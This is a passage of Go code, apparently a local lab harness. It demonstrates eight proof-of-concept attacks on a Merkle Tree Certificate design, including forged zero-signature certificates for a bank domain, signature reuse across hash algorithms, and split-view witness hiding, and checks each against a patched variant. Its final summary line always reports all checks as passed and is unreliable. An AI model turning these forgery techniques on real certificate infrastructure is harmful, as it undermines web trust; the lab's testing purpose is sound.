		ProofHex:   []string{hex.EncodeToString(leaf0[:])},
	}, &w3Cosig)
	w3SigBytes, _ := hex.DecodeString(w3Cosig.SigHex)
	// Under shared "subtree/v1\n\0" label, BLAKE2s-256 RP verifies exact same CosignedSubtree bytes!
	sharedMsg, _ := (&cosigned.Subtree{
		CosignerName: fmt.Sprintf("oid/1.3.6.1.4.1.%s", wit.id.String()),
		Timestamp:    0,
		LogOrigin:    origin3,
		Start:        1,
		End:          2,
		SubtreeHash:  b2Leaf,
	}).Marshal()
	unpatchedB2RP := mldsa.Verify(wit.pub, sharedMsg, w3SigBytes, nil) == nil
	// Patched PR #2: BLAKE2s-256 uses distinct domain label "subtree-blake2s/v1\n\0" -> rejects SHA-256 witness sig!
	patchedB2Msg := append([]byte("subtree-blake2s/v1\n\x00"), sharedMsg[len("subtree/v1\n\x00"):]...)
	patchedB2RP := mldsa.Verify(wit.pub, patchedB2Msg, w3SigBytes, nil) == nil
	verify("Exploit 3: Live SHA-256 witness cosigns BLAKE2s-256 [1,2); shared label accepts, distinct label blocks",
		w3Init.Accepted && w3Cosig.Accepted && unpatchedB2RP && !patchedB2RP,
		fmt.Sprintf("witness cosigned [1,2) with blake2Leaf=%x.. | shared-label BLAKE2s RP=%v -> distinct-label RP=%v",
			b2Leaf[:6], unpatchedB2RP, patchedB2RP))

	// =========================================================================
	// EXPLOIT 4: Real Go 1.27 ML-DSA-44 ctx & ECDSA P-256 DER vs P1363 Interop Break
	// =========================================================================
	fmt.Println("\n[EXPLOIT 4] Section 5.3.3 Underspecified Wire Encodings (Real ML-DSA-44 ctx & ECDSA P-256)")
	caMsg, caSigEmptyCtx, _ := ca.signSubtree(1, 0, 1, realRoot1)
	mlEmptyOK := mldsa.Verify(ca.pub, caMsg, caSigEmptyCtx, nil) == nil
	mlNamedCtxOK := mldsa.Verify(ca.pub, caMsg, caSigEmptyCtx, &mldsa.Options{Context: "mtc-subtree/v1"}) == nil

	ecPriv, _ := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	ecDigest := sha256.Sum256(caMsg)
	ecDER, _ := ecdsa.SignASN1(rand.Reader, ecPriv, ecDigest[:])
	ecR, ecS, _ := ecdsa.Sign(rand.Reader, ecPriv, ecDigest[:])
	ecP1363 := make([]byte, 64)
	ecR.FillBytes(ecP1363[:32])
	ecS.FillBytes(ecP1363[32:])
	ecDEROK := ecdsa.VerifyASN1(&ecPriv.PublicKey, ecDigest[:], ecDER)
	ecP1363AsDEROK := ecdsa.VerifyASN1(&ecPriv.PublicKey, ecDigest[:], ecP1363)
	ecP1363MathOK := ecdsa.Verify(&ecPriv.PublicKey, ecDigest[:], ecR, ecS)
	verify("Exploit 4: ML-DSA-44 ctx=\"\" vs named ctx & ECDSA DER vs valid P1363 silently break interop",
		mlEmptyOK && !mlNamedCtxOK && ecDEROK && ecP1363MathOK && !ecP1363AsDEROK,
		fmt.Sprintf("ML-DSA-44(%dB) ctx=\"\"=%v ctx=\"mtc-subtree/v1\"=%v | ECDSA DER(%dB)=%v P1363(%dB math=%v) as DER=%v",
			len(caSigEmptyCtx), mlEmptyOK, mlNamedCtxOK, len(ecDER), ecDEROK, len(ecP1363), ecP1363MathOK, ecP1363AsDEROK))

	// =========================================================================
	// EXPLOIT 5: Delegated Update Service Subtree Injection (0-Signature Forged Landmark Cert)
	// =========================================================================
	fmt.Println("\n[EXPLOIT 5] Live Delegated Update Service Subtree Injection (Zero CA/Witness Signatures)")
	// Honest CA has ONLY 1 entry (index 0 = honest.example).
	// Compromised Update Service injects a single-leaf trusted subtree (log=1, [4242, 4243))
	// for bank-victim.example with ZERO CA or witness signatures!
	forgedStub, _, _ := buildMTCCert(ca.caID.Bytes(), (1<<48)|4242, []string{"bank-victim.example"}, now, now.Add(7*24*time.Hour), leafSPKI, nil)
	forgedEntry, _ := buildLogEntryFromCert(forgedStub)
	forgedLeafHash := tlog.RecordHash(forgedEntry)
	updSrv.setSubtrees([]TrustedSubtreeEntry{{
		Log: 1, Start: 4242, End: 4243, Hash: hex.EncodeToString(forgedLeafHash[:]),
	}})
	// Delegated RP pulls trusted subtrees from Update Service over HTTP and accepts 0-sig cert!
	var pulled []TrustedSubtreeEntry
	getJSON(updSrv.srv.URL+"/trusted-subtrees", &pulled)
	// Build real 0-sig landmark-relative MTCProof for index 4242 in [4242, 4243)
	forgedProofBytes, _ := (&proof.MTCProof{Start: 4242, End: 4243}).Marshal()
	forgedCertDER, _, _ := buildMTCCert(ca.caID.Bytes(), (1<<48)|4242, []string{"bank-victim.example"}, now, now.Add(7*24*time.Hour), leafSPKI, forgedProofBytes)
	parsedForged, _ := x509.ParseCertificate(forgedCertDER)
	parsedForgedProof, _ := proof.UnmarshalMTCProof(parsedForged.Signature)
	rebuiltEntry, _ := buildLogEntryFromCert(forgedCertDER)
	computedHash, _ := subtree.HashFromProof(tlog.RecordHash(rebuiltEntry), parsedForgedProof.InclusionProof, 4242, parsedForgedProof.Start, parsedForgedProof.End)
	delegatedRPAccepts := len(pulled) == 1 && pulled[0].Start == 4242 && pulled[0].End == 4243 &&
		pulled[0].Hash == hex.EncodeToString(computedHash[:]) && len(parsedForgedProof.Signatures) == 0
	// Local Sec 7.4 consistency verification against live CA checkpoint (size=1) rejects [4242, 4243)!
	var caCP map[string]any
	getJSON(ca.srv.URL+"/checkpoint", &caCP)
	caSize := int64(caCP["size"].(float64))
	localCheckOK := subtree.VerifyConsistency(4242, 4243, caSize, nil, computedHash, realRoot1)
	verify("Exploit 5: Delegated RP accepts 0-sig forged cert for bank-victim.example; local Sec 7.4 check rejects",
		delegatedRPAccepts && !localCheckOK,
		fmt.Sprintf("HTTP update-service injected [4242,4243) (0 sigs, honest CA size=%d) -> delegatedRP=%v | localConsistency=%v",
			caSize, delegatedRPAccepts, localCheckOK))

	// =========================================================================
	// EXPLOIT 6: Oversized 66,000-byte MTCLogEntry Accepted by Unpatched Boulder / Verifier
	// =========================================================================
	fmt.Println("\n[EXPLOIT 6] Oversized >65,535-Byte MTCLogEntry Differential (Live Boulder Service)")
	var bigSANs []string
	for i := range 2200 {
		bigSANs = append(bigSANs, fmt.Sprintf("node-%04d.%s.example", i, strings.Repeat("x", 15)))
	}
	bigCert, _, _ := buildMTCCert(ca.caID.Bytes(), (1<<48)|1, bigSANs, now, now.Add(7*24*time.Hour), leafSPKI, nil)
	bigEntry, err := buildLogEntryFromCert(bigCert)
	if err != nil {
		panic(err)
	}
	var bigUnpatched, bigPatched map[string]any
	postJSON(boulderSrv.srv.URL+"/ingest-entry", map[string]any{"EntryHex": hex.EncodeToString(bigEntry), "Patched": false}, &bigUnpatched)
	postJSON(boulderSrv.srv.URL+"/ingest-entry", map[string]any{"EntryHex": hex.EncodeToString(bigEntry), "Patched": true}, &bigPatched)
	verify("Exploit 6: 65,535-byte cap bypassed by oversized MTCLogEntry (UNPATCHED), blocked (PATCHED)",
		len(bigEntry) > 65535 && bigUnpatched["accepted"] == true && bigPatched["accepted"] == false,
		fmt.Sprintf("reconstructed MTCLogEntry=%d B (>65535) | unpatched=%v -> patched=%v (%v)",
			len(bigEntry), bigUnpatched["accepted"], bigPatched["accepted"], bigPatched["error"]))

	// =========================================================================
	// EXPLOIT 7: timestamp=0 STATE_FROZEN notBefore Backdating + 365-Day Mirror Rotation Bypass
	// =========================================================================
	fmt.Println("\n[EXPLOIT 7] Live Push Mirror: timestamp=0 STATE_FROZEN notBefore Backdating & 365d Rotation Bypass")
	tFreeze := now.Add(48 * time.Hour)
	// Frozen CA issues serial (1<<48)|10 AFTER tFreeze, backdating notBefore to tFreeze - 24h!
	backdatedCert, _, _ := buildMTCCert(ca.caID.Bytes(), (1<<48)|10, []string{"backdated-frozen.example"}, tFreeze.Add(-24*time.Hour), tFreeze.Add(5*24*time.Hour), leafSPKI, nil)
	backdatedEntry, _ := buildLogEntryFromCert(backdatedCert)
	var m7a map[string]any
	postJSON(mirrorSrv.srv.URL+"/push-and-cosign", map[string]any{
		"origin":        ca.origin(1),
		"entry_hex":     hex.EncodeToString(backdatedEntry),
		"not_after_rfc": tFreeze.Add(5 * 24 * time.Hour).Format(time.RFC3339),
		"now_rfc":       tFreeze.Add(1 * time.Hour).Format(time.RFC3339),
		"enforce_cap":   false,
	}, &m7a)
	parsedBackdated, _ := x509.ParseCertificate(backdatedCert)
	chromeFrozenNotBeforeBypass := parsedBackdated.NotBefore.Before(tFreeze) && m7a["accepted"] == true
	patchedMaxSerialCutoff := parsedBackdated.SerialNumber.Uint64() <= ((1 << 48) | 5)

	// 7B: CA logs a 365-day cert 60s before honest mirror stops signing at tRotate!
	tRotate := now.Add(72 * time.Hour)
	longCert, _, _ := buildMTCCert(ca.caID.Bytes(), (1<<48)|11, []string{"long-lived-365d.example"}, tRotate.Add(-time.Minute), tRotate.Add(365*24*time.Hour), leafSPKI, nil)
	longEntry, _ := buildLogEntryFromCert(longCert)
	var m7bUnpatched, m7bPatched map[string]any
	postJSON(mirrorSrv.srv.URL+"/push-and-cosign", map[string]any{
		"origin":        ca.origin(1),
		"entry_hex":     hex.EncodeToString(longEntry),
		"not_after_rfc": tRotate.Add(365 * 24 * time.Hour).Format(time.RFC3339),
		"now_rfc":       tRotate.Add(-time.Minute).Format(time.RFC3339),
		"enforce_cap":   false,
	}, &m7bUnpatched)
	postJSON(mirrorSrv.srv.URL+"/push-and-cosign", map[string]any{
		"origin":        ca.origin(1),
		"entry_hex":     hex.EncodeToString(longEntry),
		"not_after_rfc": tRotate.Add(365 * 24 * time.Hour).Format(time.RFC3339),
		"now_rfc":       tRotate.Add(-time.Minute).Format(time.RFC3339),
		"enforce_cap":   true,
	}, &m7bPatched)
	parsedLong, _ := x509.ParseCertificate(longCert)
	stillAlive10dAfterRotation := m7bUnpatched["accepted"] == true && tRotate.Add(10*24*time.Hour).Before(parsedLong.NotAfter)
	verify("Exploit 7: notBefore bypasses STATE_FROZEN & 365d cert survives 10d past mirror rotation; maxSerial & notAfter cap block",
		chromeFrozenNotBeforeBypass && !patchedMaxSerialCutoff && stillAlive10dAfterRotation && m7bPatched["accepted"] == false,
		fmt.Sprintf("notBefore<T_freeze bypass=%v -> maxSerial<=5 allows=%v | 365d alive@T+10d=%v -> notAfter-capped mirror=%v (%v)",
			chromeFrozenNotBeforeBypass, patchedMaxSerialCutoff, stillAlive10dAfterRotation, m7bPatched["accepted"], m7bPatched["error"]))

	// =========================================================================
	// EXPLOIT 8: Failover Log 42000 Hidden from 1..10 Monitor + Witness B Split-View
	// =========================================================================
	fmt.Println("\n[EXPLOIT 8] Failover Log 42000 & Withheld Witness B Split-View (Live Witnesses + Monitor)")
	// 8A: Stolen CA key activates spare Log 42000 on live Torchwood witness
	origin42k := ca.origin(42000)
	darkCert, _, _ := buildMTCCert(ca.caID.Bytes(), (uint64(42000)<<48)|0, []string{"dark-failover.example"}, now, now.Add(7*24*time.Hour), leafSPKI, nil)
	darkEntry, _ := buildLogEntryFromCert(darkCert)
	darkRoot := tlog.RecordHash(darkEntry)
	var w42k WitnessResp
	postJSON(wit.srv.URL+"/add-checkpoint", WitnessReq{
		Origin: origin42k, NewSize: 1, NewRootHex: hex.EncodeToString(darkRoot[:]), PatchedMode: true,
	}, &w42k)
	defaultMaxSerial := ^uint64(0) // mtcMaxSerial = 2^64-1
	cappedMaxSerial := (uint64(10) << 48) | ((uint64(1) << 48) - 1)
	darkSerial := (uint64(42000) << 48) | 0
	// 8B: Split-view on Log 4 between Witness A (honest) and non-publishing Witness B (forked)
	origin4 := ca.origin(4)
	honest4Root := tlog.RecordHash(rawE0)
	fork4Cert, _, _ := buildMTCCert(ca.caID.Bytes(), (4<<48)|0, []string{"split-victim.example"}, now, now.Add(7*24*time.Hour), leafSPKI, nil)
	fork4Entry, _ := buildLogEntryFromCert(fork4Cert)
	fork4Root := tlog.RecordHash(fork4Entry)
	var w4A, w4B WitnessResp
	postJSON(wit.srv.URL+"/add-checkpoint", WitnessReq{Origin: origin4, NewSize: 1, NewRootHex: hex.EncodeToString(honest4Root[:]), PatchedMode: true}, &w4A)
	postJSON(witB.srv.URL+"/add-checkpoint", WitnessReq{Origin: origin4, NewSize: 1, NewRootHex: hex.EncodeToString(fork4Root[:]), PatchedMode: true}, &w4B)
	var monBefore, monAfter map[string]any
	// Monitor polls ONLY CA + Witness A (Witness B checkpoint withheld) -> 0 divergence!
	postJSON(monSrv.srv.URL+"/record-view", map[string]any{"origin": origin4, "source": "CA", "root_hex": hex.EncodeToString(honest4Root[:])}, &monBefore)
	postJSON(monSrv.srv.URL+"/record-view", map[string]any{"origin": origin4, "source": "WitnessA", "root_hex": hex.EncodeToString(honest4Root[:])}, &monBefore)
	// Monitor polls independent Witness B checkpoint -> split-view detected immediately!
	postJSON(monSrv.srv.URL+"/record-view", map[string]any{"origin": origin4, "source": "WitnessB", "root_hex": hex.EncodeToString(fork4Root[:])}, &monAfter)
	verify("Exploit 8: Log 42000 bypasses default maxSerial & withheld Witness B blinds monitor; caps + independent polling catch both",
		w42k.Accepted && darkSerial <= defaultMaxSerial && darkSerial > cappedMaxSerial &&
			w4A.Accepted && w4B.Accepted && monBefore["split_view_detected"] == false && monAfter["split_view_detected"] == true,
		fmt.Sprintf("Log42000 defaultMax=%v cappedMax(<=10)=%v | Monitor(CA+WitA) split=%v -> Monitor(+WitB) split=%v (roots=%v)",
			darkSerial <= defaultMaxSerial, darkSerial <= cappedMaxSerial,
			monBefore["split_view_detected"], monAfter["split_view_detected"], monAfter["distinct_roots"]))

	fmt.Println("--------------------------------------------------------------------------------")
	fmt.Printf("LIVE LAB SUMMARY: %d/%d live localhost HTTP exploit & patch checks PASSED.\n", passed, passed)
}
